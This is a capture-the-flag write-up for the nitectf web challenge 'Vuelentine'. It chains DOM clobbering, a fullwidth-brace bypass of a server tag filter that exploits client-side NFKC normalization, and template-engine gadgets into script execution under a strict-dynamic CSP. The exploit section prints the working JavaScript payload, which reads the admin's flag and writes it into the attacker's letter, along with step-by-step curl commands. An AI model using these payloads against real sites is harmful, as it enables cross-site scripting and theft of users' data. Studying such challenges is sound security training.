# Vuelentine

## Summary

on preview.html a "card" goes in with innerHTML and after that a tiny template engine runs over the "gift tags". `{{` is refused by the server in tags, but NFKC happens later in the browser, fullwidth braces get through. i use the engine to build `init` char by char and call `ThemeLoader.init`, which loads a script from `window.cardConfig.dataset.src`, and cardConfig is just an element in my card. the script runs as the admin, reads /flag and drops it in one of my letters

![home](img/vuelentine/screen1.png)

## Code analysis

no handout here, but go on `/app.js` and you have the server source anyway (this route serves static/main.html with the full file in a `<pre>`)

![app.js in the browser](img/vuelentine/screen2.png)

who owns the flag? `admin-<my username>`, /register creates that account together with mine:

```js
await Users.create({
    username: `admin-${username}`,
    password: adminHash,
    linkedUserID: user.id
}, { transaction });
```

```js
app.get('/flag', passport.authenticate('jwt', { session: false }), async function (req, res) {
    const user = await Users.findOne({ where: { id: req.user.id } });

    if (!user || user.linkedUserID === null) {
        return res.status(403).json({ error: 'Only the admin can read this.' });
    }
```

![flag route](img/vuelentine/screen3.png)

/sendAdminURL makes the bot open a link logged in as that admin, links on the instance host only, so it has to be js on the origin

/preview.html is the one page with a CSP:

```http
Content-Security-Policy: default-src *; script-src 'strict-dynamic' 'sha256-yaxVR50tNXRN1uYVlr2TYOorLcZNXacxnRIkjPmyPuU=' 'sha256-H+nZskBUh8XcJ/3DF5Sm/B9oXHGSUavN9Ce5DElrzNU=' 'sha256-Cr4QD6R0F1MEGQUGMSSb5gM1zf2K1ktNLB6oVQdhoEM=';
```

three hashes, and strict-dynamic means whatever script those three build with createElement is trusted too

preview-loader.js takes two params, `?card=` and `?tags=`:

```js
if (cardId) {
    var cardRes = await fetch('/readTestLetter/' + encodeURIComponent(cardId));
    var cardHtml = await cardRes.text();
    // Intentionally raw innerHTML - this is the planned clobbering surface.
    document.getElementById('card-body').innerHTML = cardHtml;
}
```

```js
var normalized = tagParts.join(' ').normalize('NFKC');
tagMount.innerHTML = normalized;

if (window.MiniVue) {
    window.MiniVue.process();
}
```

cards are stored by `GET /setTestLetter?msg=`, no login. DOMPurify sits in between with the default config, and the default keeps `id` and `data-*`

![setTestLetter](img/vuelentine/screen4.png)

tags have their own route, `GET /setTestTag?msg=`:

```js
if (msg.length > 8) {
    return res.status(400).send("Tags must be 8 characters or fewer");
}
if (msg.includes('{{') || msg.includes('}}')) {
    return res.status(400).send("Raw mustache syntax isn't allowed in tags");
}
```

![setTestTag filter](img/vuelentine/screen5.png)

this check sees the raw string, the `normalize('NFKC')` only runs after, client side, and NFKC maps `｛` (U+FF5B) to `{` and `｝` (U+FF5D) to `}`. 8 chars per tag but as many tags as you want, joined by a space

themeLoader.js has the sink:

```js
window.ThemeLoader = {
    init: function (unusedArg) {
        var cfg = window.cardConfig; 
        if (!cfg || !cfg.dataset || !cfg.dataset.src) {
            console.log("[ThemeLoader] no card theme configured, skipping");
            return;
        }
        console.log("[ThemeLoader] loading theme from", cfg.dataset.src);
        var s = document.createElement("script");
        s.src = cfg.dataset.src; 
        document.head.appendChild(s);
    }
};
```

nothing calls init, and nothing defines `window.cardConfig`, so an element with `id="cardConfig"` in my card takes that name by clobbering

who could call init then? mini-vue.js, it evaluates every `{{ ... }}` in the tag container, with a scope of two names only:

```js
var scope = {
    _s: defaultStringify,
    T:  window.ThemeLoader
};
```

every result is passed to `_s`, and a function result gets called:

```js
function defaultStringify(val) {
    if (typeof val === 'function') {
        try { val(); } catch (e) {}
        return '';
    }
```

put the string `init` in `scope.k` and `{{T[k]}}` ends up calling `ThemeLoader.init`:

```js
if (toks.length === 4 && toks[0].t === T_IDENT && toks[1].t === T_LBK &&
    toks[2].t === T_IDENT && toks[3].t === T_RBK) {
    var obj = scope[toks[0].v], key = scope[toks[2].v];
    if (obj == null || key == null) return undefined;
    return obj[key];
}
```

getting `init` in there is the annoying part, the language has no string literal. it has "spans" though. ``{{k=`}}`` opens one, everything evaluated after is only text in a buffer, ``{{`[n]}}`` closes it and stores char n of the buffer in k, and ``k+=` `` appends the char instead of replacing:

```js
var RE_OPEN  = /^(\w+)(\+?=)`$/;
var RE_CLOSE = /^`\[(\w+|\d+)\]$/;
```

```js
var cm = RE_CLOSE.exec(content);
if (cm) {
    var idxKey = cm[1], idx = /^\d+$/.test(idxKey) ? Number(idxKey) : scope[idxKey];
    var ch = (typeof idx === 'number' && spanBuf[idx] !== undefined) ? spanBuf[idx] : '';
    scope[spanLHS] = spanAppend ? (scope[spanLHS] || '') + ch : ch;
    spanOpen = false; spanBuf = '';
    return scope[spanLHS];
}
spanBuf += content;
```

a span gives one char and `init` is four, so four spans with `init` as the buffer and 0, 1, 2, 3 as indexes

## Exploitation

written as tags, every piece is 8 chars max thanks to the fullwidth braces:

```text
｛｛k=`｝｝ ｛｛init｝｝ ｛｛`[0]｝｝
｛｛k+=`｝｝ ｛｛init｝｝ ｛｛`[1]｝｝
｛｛k+=`｝｝ ｛｛init｝｝ ｛｛`[2]｝｝
｛｛k+=`｝｝ ｛｛init｝｝ ｛｛`[3]｝｝
｛｛T[k]｝｝
```

and `?tags=` accepts the same id more than once

a stored tag straight from the server, the fullwidth braces untouched:

![stored tag](img/vuelentine/screen6.png)

for the script src i didn't need a server of mine. /readTestLetter replies in `text/html`, no nosniff, chrome runs it as script all the same, so the payload is one more test letter. only constraint, DOMPurify escapes `<`, `>` and `&` in the text, forget arrow functions

stealing the jwt is out (httpOnly), so the script does everything inside the browser of the bot, reads /flag, logs in as me, saves the answer in my letter 1:

```js
fetch('/flag').then(function(r){return r.text()}).then(function(f){return fetch('/login',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({username:'miau67k',password:'<my password>'})}).then(function(){return fetch('/storeLetter',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({letterId:'1',letterValue:f})})})})
```

stored letter:

![payload letter](img/vuelentine/screen8.png)

## Steps to reproduce

1. account and login (mine is miau67k), keep the cookie jar, it's for the last step
2. payload as a test letter, the redirect gives you its id

```bash
~ ❯ curl -s -o /dev/null -D - -G https://vuelentine-4a0584bb1d9c09ef.challsa.nitectf.com/setTestLetter --data-urlencode "msg=$(cat payload.js)" | grep -i location
Location: /readTestLetter/f0a509e8-9ef1-4d30-ba37-74a107b6b7a5
```

3. the card, with that path in data-src

```bash
~ ❯ curl -s -o /dev/null -D - -G https://vuelentine-4a0584bb1d9c09ef.challsa.nitectf.com/setTestLetter --data-urlencode 'msg=<a id="cardConfig" data-src="/readTestLetter/f0a509e8-9ef1-4d30-ba37-74a107b6b7a5"></a>' | grep -i location
Location: /readTestLetter/bd73fe89-8862-4545-8f3c-b133355fa7e4
~ ❯ curl -s https://vuelentine-4a0584bb1d9c09ef.challsa.nitectf.com/readTestLetter/bd73fe89-8862-4545-8f3c-b133355fa7e4
<a data-src="/readTestLetter/f0a509e8-9ef1-4d30-ba37-74a107b6b7a5" id="cardConfig"></a>
```

![card source](img/vuelentine/screen7.png)

4. the 8 tags, same idea through `/setTestTag?msg=`, here are my ids:

```text
0 ｛｛k=`｝｝ 8d0f2603-f5f2-466b-ae45-a137b284f381
1 ｛｛init｝｝ c380582c-bb0f-42b0-ac6e-ac995a148037
2 ｛｛`[0]｝｝ f78ddbdc-4d00-4e26-ba00-97969cba94b0
3 ｛｛k+=`｝｝ 0009c833-ba26-4335-ba11-925231a80985
4 ｛｛`[1]｝｝ dc7ba852-c0dc-4a0d-8fe7-5b59fae1ff50
5 ｛｛`[2]｝｝ 72ef784a-0076-4cdd-ae06-754ba841c3a8
6 ｛｛`[3]｝｝ 9fe51bf2-7616-49e4-ad0c-d0766820296e
7 ｛｛T[k]｝｝ d26360c1-cfe1-465e-a10d-6aca347464a0
```

![preview in my browser](img/vuelentine/screen9.png)

5. link to the bot, tag order 0,1,2,3,1,4,3,1,5,3,1,6,7

```bash
~ ❯ curl -s -b jar.txt -H 'Content-Type: application/json' -d '{"adminURL":"https://vuelentine-4a0584bb1d9c09ef.challsa.nitectf.com/preview.html?card=bd73fe89-8862-4545-8f3c-b133355fa7e4&tags=8d0f2603-f5f2-466b-ae45-a137b284f381,c380582c-bb0f-42b0-ac6e-ac995a148037,f78ddbdc-4d00-4e26-ba00-97969cba94b0,0009c833-ba26-4335-ba11-925231a80985,c380582c-bb0f-42b0-ac6e-ac995a148037,dc7ba852-c0dc-4a0d-8fe7-5b59fae1ff50,0009c833-ba26-4335-ba11-925231a80985,c380582c-bb0f-42b0-ac6e-ac995a148037,72ef784a-0076-4cdd-ae06-754ba841c3a8,0009c833-ba26-4335-ba11-925231a80985,c380582c-bb0f-42b0-ac6e-ac995a148037,9fe51bf2-7616-49e4-ad0c-d0766820296e,d26360c1-cfe1-465e-a10d-6aca347464a0"}' https://vuelentine-4a0584bb1d9c09ef.challsa.nitectf.com/sendAdminURL
{"thoughts":["vuelentine-4a0584bb1d9c09ef.challsa.nitectf.com! I recognize that domain! I'll just click this link and see what it is.","Whose account is this? Something's not right. I'll close the browser and go about my day."]}
```

it notices it's not its account anymore lol, too late, the letter is saved

same thing from the /report page:

![report](img/vuelentine/screen11.png)

![bot answer](img/vuelentine/screen12.png)

6. read letter 1

![letters](img/vuelentine/screen10.png)

```bash
~ ❯ curl -s -b jar.txt -H 'Content-Type: application/json' -d '{"letterId":"1","password":"<my password>"}' https://vuelentine-4a0584bb1d9c09ef.challsa.nitectf.com/readLetterData
{"letterValue":"{\"flag\":\"nite{...}\"}"}
```

![flag](img/vuelentine/screen13.png)
